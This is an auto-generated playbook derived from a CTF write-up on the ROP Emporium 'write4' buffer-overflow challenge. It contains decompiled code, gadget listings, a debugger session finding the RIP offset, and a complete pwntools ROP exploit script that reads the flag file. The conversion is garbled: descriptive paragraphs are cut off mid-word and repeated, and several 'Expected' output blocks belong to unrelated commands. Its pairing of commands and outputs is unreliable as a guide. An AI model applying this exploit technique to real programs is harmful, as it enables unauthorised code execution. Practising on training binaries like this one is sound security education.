# write4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A26BC63B6434CF9`
> Repository: V3innn/ctf-writeups
> Original path: rop_emporium/write4/README.md
> Source: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/rop_emporium/write4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

First, we check what security mitigations are enabled in the binary. We see that has Partial RELRO, so we can still overwrite the GOT (Global Offset Table), but we don't care about that for this attack. No canary found (stack canary), so we don't have to leak or brute-force them in order to perform a buffer overflow. And final No PIE, meaning the binary isn't Position-independent executable and the memory layout will remain consistent across executions, so we can hardcode binary's addresses without any problem. When we run the binary normally, it just takes an input and then terminates.

## Concept

We opened the program in IDA and saw that the pwnme function is called by main but we can't see what actual does cause it's been called threw Procedure Linkage Table (PLT). Simply, the PLT's main job is to help the program call functions from shared libraries without knowing their exact memory address at compile time. So, we will reverse the given library, libwrite4.so pwnme function from write4 binary: pwnme function from libwrite4.so library: We can clearly see the vulnerability in the code. Our buffer is only 32 bytes and the read allows to read up to 512 bytes (0x200 in hex). So we have a buffer overflow here. Our goal is to print the flag but this time we haven't any /bin/cat flag.txt s

## Objective

Reproduce the documented solution for write4 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/4 snippets parsed; none executed.

## Indicators

- First Look
- Analysis
- Analysis (command 2)
- Analysis (command 3)

## Tools

python, pwntools, gdb, checksec, strings, file

## Phases

### analysis: First Look

First, we check what security mitigations are enabled in the binary. We see that has Partial RELRO, so we can still overwrite the GOT (Global Offset Table), but we don't care about that for this attack. No canary found (stack canary), so we don't have to leak or brute-force them in order to perform a buffer overflow. And final No PIE, meaning the binary isn't Position-independent executable and the memory layout will remain consistent across executions, so we can hardcode binary's addresses with

```bash
./write4
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

testing
Thank you!
```

**Expected:** $ pwn checksec write4
[*] '/home/vein/sec/rop_emporium/write4/write4'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    RUNPATH:  b'.'

### analysis: Analysis

We opened the program in IDA and saw that the pwnme function is called by main but we can't see what actual does cause it's been called threw Procedure Linkage Table (PLT). Simply, the PLT's main job is to help the program call functions from shared libraries without knowing their exact memory address at compile time. So, we will reverse the given library, libwrite4.so pwnme function from write4 binary: pwnme function from libwrite4.so library: We can clearly see the vulnerability in the code. O

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  pwnme(argc, argv, envp);
  return 0;
}
```

**Expected:** $ ropper -f write4 --search pop | grep -E 'r14|rdi'
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop
[INFO] File: write4
0x000000000040068c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068e: pop r13; pop r14; pop r15; ret;
0x0000000000400690: pop r14; pop r15; ret;
0x000000000040068b: pop rbp; pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068f: pop rbp; pop r14; pop r15; ret;
0x0000000000400693: pop rdi; ret;
0x000000000040068d: pop rsp; pop r13; pop r14; pop r15; ret;

### analysis: Analysis (command 2)

We opened the program in IDA and saw that the pwnme function is called by main but we can't see what actual does cause it's been called threw Procedure Linkage Table (PLT). Simply, the PLT's main job is to help the program call functions from shared libraries without knowing their exact memory address at compile time. So, we will reverse the given library, libwrite4.so pwnme function from write4 binary: pwnme function from libwrite4.so library: We can clearly see the vulnerability in the code. O

```c
int pwnme()
{
  char s[32]; // [rsp+0h] [rbp-20h] BYREF

  setvbuf(stdout, 0LL, 2, 0LL);
  puts("write4 by ROP Emporium");
  puts("x86_64\n");
  memset(s, 0, sizeof(s));
  puts("Go ahead and give me the input already!\n");
  printf("> ");
  read(0, s, 0x200uLL);
  return puts("Thank you!");
}
```

**Expected:** $ ropper -f write4 --search pop | grep -E 'r14|rdi'
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop
[INFO] File: write4
0x000000000040068c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068e: pop r13; pop r14; pop r15; ret;
0x0000000000400690: pop r14; pop r15; ret;
0x000000000040068b: pop rbp; pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068f: pop rbp; pop r14; pop r15; ret;
0x0000000000400693: pop rdi; ret;
0x000000000040068d: pop rsp; pop r13; pop r14; pop r15; ret;

### analysis: Analysis (command 3)

We opened the program in IDA and saw that the pwnme function is called by main but we can't see what actual does cause it's been called threw Procedure Linkage Table (PLT). Simply, the PLT's main job is to help the program call functions from shared libraries without knowing their exact memory address at compile time. So, we will reverse the given library, libwrite4.so pwnme function from write4 binary: pwnme function from libwrite4.so library: We can clearly see the vulnerability in the code. O

```bash
readelf -SW write4 | grep -E '\.bss|\.data'
  [23] .data             PROGBITS        0000000000601028 001028 000010 00  WA  0   0  8
  [24] .bss              NOBITS          0000000000601038 001038 000008 00  WA  0   0  1
```

**Expected:** $ ropper -f write4 --search pop | grep -E 'r14|rdi'
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop
[INFO] File: write4
0x000000000040068c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068e: pop r13; pop r14; pop r15; ret;
0x0000000000400690: pop r14; pop r15; ret;
0x000000000040068b: pop rbp; pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068f: pop rbp; pop r14; pop r15; ret;
0x0000000000400693: pop rdi; ret;
0x000000000040068d: pop rsp; pop r13; pop r14; pop r15; ret;

### exploitation: Exploit

Before we procced to our attack we must find the offset to the instruction pointer (RIP) to be able to redirect program execution to wherever we want. For this we will use pwndbg and create some De Bruijn Sequences. De Bruijn Sequences just does the work much easier. More about it : https://ir0nstone.gitbook.io/notes/binexp/stack/de-bruijn-sequences So the the offset to RIP is 40 bytes and now we can procced to our final payload. Here my exploit script:

```asm
pwndbg> r
Starting program: /home/vein/sec/rop_emporium/write4/write4
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaa
Thank you!

Program received signal SIGSEGV, Segmentation fault.
0x00007ffff7c00942 in pwnme () from ./libwrite4.so
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]────────────────────
 RAX  0xb
 RBX  0x7fffffffdc48 —▸ 0x7fffffffded0 ◂— '/home/vein/sec/rop_emporium/write4/write4'
 RCX  0x7ffff7b0fd90 (write+16) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0
 RDI  0x7ffff7bf3710 (_IO_stdfile_1_lock) ◂— 0
 RSI  0x7ffff7bf2643 (_IO_2_1_stdout_+131) ◂— 0xbf3710000000000a /* '\n' */
 R8   0x4006a0 (__libc_csu_fini) ◂— repz ret
 R9   0x7ffff7fcbe20 (_dl_fini) ◂— push rbp
 R10  0x7ffff7a25a00 ◂— 0x10001200001be4
 R11  0x202
 R12  0
 R13  0x7fffffffdc58 —▸ 0x7fffffffdefa ◂— 'SHELL=/bin/bash'
 R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe2e0 ◂— 0
 R15  0
 RBP  0x6161616161616165 ('eaaaaaaa')
 RSP  0x7fffffffdb28 ◂— 0x6161616161616166 ('faaaaaaa')
 RIP  0x7ffff7c00942 (pwnme+152) ◂— ret
─────────────────────────────[ DISASM / x86-64 / set emulate on ]─────────────────────────────
 ► 0x7ffff7c00942     ret                                
    ↓

──────────────────────────────────────────[ STACK ]───────────────────────────────────────────
00:0000│ rsp 0x7fffffffdb28 ◂— 0x6161616161616166 ('faaaaaaa')
01:0008│     0x7fffffffdb30 ◂— 0x6161616161616167 ('gaaaaaaa')
02:0010│     0x7fffffffdb38 ◂— 0x7f0a61616168
03:0018│     0x7fffffffdb40 —▸ 0x7fffffffdc30 —▸ 0x7fffffffdc38 ◂— 0x38 /* '8' */
04:0020│     0x7fffffffdb48 —▸ 0x400607 (main) ◂— push rbp
05:0028│     0x7fffffffdb50 ◂— 0x100400040 /* '@' */
06:0030│     0x7fffffffdb58 —▸ 0x7fffffffdc48 —▸ 0x7fffffffded0 ◂— '/home/vein/sec/rop_emporium/write4/write4'
07:0038│     0x7fffffffdb60 —▸ 0x7fffffffdc48 —▸ 0x7fffffffded0 ◂— '/home/vein/sec/rop_emporium/write4/write4'
────────────────────────────────────────[ BACKTRACE ]─────────────────────────────────────────
 ► 0   0x7ffff7c00942 pwnme+152
   1 0x6161616161616166
   2 0x6161616161616167
   3   0x7f0a61616168
   4   0x7fffffffdc30
   5         0x400607 main
──────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> cyclic -l 0x6161616161616166
Finding cyclic pattern of 8 bytes: b'faaaaaaa' (hex: 0x6661616161616161)
Found at offset 40
```

### exploitation: Exploit (command 2)

Before we procced to our attack we must find the offset to the instruction pointer (RIP) to be able to redirect program execution to wherever we want. For this we will use pwndbg and create some De Bruijn Sequences. De Bruijn Sequences just does the work much easier. More about it : https://ir0nstone.gitbook.io/notes/binexp/stack/de-bruijn-sequences So the the offset to RIP is 40 bytes and now we can procced to our final payload. Here my exploit script:

```python
#!/usr/bin/env python3
from pwn import *
  
elf = context.binary = ELF('./write4', checksec=False)
p = process()
#p = gdb.debug(elf.path, gdbscript='''break main, c''')
context.log_level = 'debug'
  
padding = b'a' * 40
  
# usefulGadgets
mov_r14_r15 = p64(0x400628)      # mov QWORD PTR [r14],r15
pop_r14_pop_r15 = p64(0x400690)  # pop r14; pop r15; ret;
pop_rdi = p64(0x400693)          # pop rdi; ret;
pop_r15 = p64(0x400692)          # pop r15; ret;

# useful ELF sections
bss_addr = p64(elf.bss())
# .data section works also
#data_addr = p64(0x0000000000601028) # .data addr

# print_file()
print_file = p64(elf.sym.print_file)

# first we want to mov string "flag.txt" into .bss section
# to be able to call it later as a parameter to the the print_file 
# function then we overflow the buffer with 40 bytes to redirect 
# program execution to print_file
payload =  padding
payload += pop_r14_pop_r15
payload += bss_addr
payload += b'flag.txt'

payload += mov_r14_r15
payload += pop_r15
payload += bss_addr

payload += pop_rdi
payload += bss_addr
payload += print_file
  
p.sendlineafter(b'> ', payload)
print(p.recvall())
```

### exploitation: Exploit (command 3)

Before we procced to our attack we must find the offset to the instruction pointer (RIP) to be able to redirect program execution to wherever we want. For this we will use pwndbg and create some De Bruijn Sequences. De Bruijn Sequences just does the work much easier. More about it : https://ir0nstone.gitbook.io/notes/binexp/stack/de-bruijn-sequences So the the offset to RIP is 40 bytes and now we can procced to our final payload. Here my exploit script:

```bash
./exploit.py
[+] Starting local process '/home/vein/sec/rop_emporium/write4/write4': pid 42200
[+] Receiving all data: Done (33B)
[*] Stopped process '/home/vein/sec/rop_emporium/write4/write4' (pid 42200)
b'<REDACTED_FLAG>\n'
```

## Source

- Repository: `V3innn/ctf-writeups`
- Path: `rop_emporium/write4/README.md`
- Commit: `2c58e3f6450274631e5d4b21e033d7d385a35f78`
- URL: https://github.com/V3innn/ctf-writeups/blob/2c58e3f6450274631e5d4b21e033d7d385a35f78/rop_emporium/write4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
